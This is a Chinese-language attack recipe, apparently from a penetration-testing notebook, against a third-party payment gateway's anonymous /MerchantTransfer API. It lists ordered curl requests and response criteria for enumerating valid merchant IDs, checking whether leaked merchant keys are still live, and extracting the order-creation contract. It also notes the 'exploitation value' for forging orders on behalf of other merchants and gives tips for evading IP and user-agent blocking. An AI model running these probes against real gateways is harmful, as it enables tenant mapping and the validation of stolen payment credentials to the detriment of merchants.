## 漏洞：Help2Pay 网关 /MerchantTransfer 服务端下单接口匿名可达 + 商户号/Key 有效性 oracle + 下单契约回显

### 前置条件
- 目标站点使用 Help2Pay 系第三方支付网关，网关 API 域名形如 `api.<pay域>`（本例 Cloudflare 前置，本机直连用 `--noproxy '*'`）。
- 需要至少一个已知有效商户号才能做正/负对照（可从同站收银台 hidden input 的 `Merchant=` 拿到，见同类「收银台明文下发 Key」条目）——没有也能先做负样本基线。
- 无需任何凭据/登录/会话。SID 参数取任意值均可（本例 SID=2618 为收银台 URL 里的值，非鉴权凭据）。

### 请求/命令（按顺序）
```bash
UA='Mozilla/5.0'; GW=https://api.<pay域>
# 1) 负样本：无效商户号 → 应回显 Invalid Merchant（商户号存在性 oracle）
curl -s --noproxy '*' -A "$UA" "$GW/MerchantTransfer?SID=2618&Merchant=XXXX"
# 2) 正样本：已知有效商户号 → 不再有 Invalid Merchant（响应可区分即 oracle 成立）
curl -s --noproxy '*' -A "$UA" "$GW/MerchantTransfer?SID=2618&Merchant=INT1353"
# 3) 带全字段 → 服务端真实校验 Key 与 Datetime，回显 Key 有效性并泄露下单契约
curl -s --noproxy '*' -A "$UA" "$GW/MerchantTransfer?SID=2618&Merchant=INT1353&Reference=TESTREF001&Currency=THB&Amount=100&Datetime=2026-11-10%2012:00:00&FrontURI=https://<站点>/&BackURI=https://<站点>/pay/callback/28&Key=<32位hex>"
```

### 判据
- 步骤1 → 200，body 为 HTML `<li>Invalid Merchant.</li>` 加 6 条 `The <Field> field is required.`（共 7 条）= 商户号无效。
- 步骤2 → 200，body 不再含 `Invalid Merchant`，只剩 7 条必填提示 = **该商户号存在/有效**（负/正响应可区分 ⇒ 商户号枚举 oracle 成立）。
- 步骤3 → 200，body 为 `<li>Invalid Key.</li>` 与/或 `<li>Datetime out of Range.</li>` = 服务端对 Key 做了真实校验并把结果结构化回显 ⇒ Key 验活 oracle 成立；同时 6 条 `The <Field> field is required.` 完整暴露服务端下单必填契约：Reference / Currency / Amount / Datetime / FrontURI / BackURI / Key。
- 任意 `SID` 值不影响结论（不是鉴权参数，别误判为需要 SID）。

### 结论与利用价值
- 该接口是**服务端到服务端面**（前端收银台不调用它；收银台只走 SessionID 版收银页），面向商户服务器，但对匿名者完全可达。
- 价值一：匿名枚举/核验商户号是否有效（存在性 oracle），可用于定位真实商户、测绘同网关下的租户。
- 价值二：配合已泄露的 Merchant + 每单 32hex Key，可离线/在线核验 Key 是否仍有效，判断密钥轮换。
- 价值三：契约回显给出服务端下单全套参数，为进一步尝试「代他人商户构造下单请求 / server-side request validation」提供入口；但注意 Key 与 Datetime 由服务端强校验，客户端不能仅凭本接口直接伪造成功下单（是测绘/前置，不是直接铸币）。

### 失败常见原因
- 无论商户号如何都只回同一套必填错误：可能 Key/校验逻辑合并报错，或该网关版本不回显字段级差异——换路径参数或先补齐必填再比较 Invalid Merchant/Key 差异。
- 全部请求 403/超时：网关按出口 IP 或 Referer/UA 限制，换干净出口、带浏览器 UA 重试。
- 拿不到有效商户号做正样本：从同站收银台 back-URI 参数或下单 pay_url 的 `Merchant=` 提取；或纯负样本也能证明「接口匿名可达 + 契约泄露」。
- 不要拿 `merchant.<pay域>/Login.aspx` 后台登录页当对照——后台为 ASP.NET WebForms，登录失败统一文案不可枚举（见 merchant 后台暴露条目），枚举面在 API 侧而非后台侧。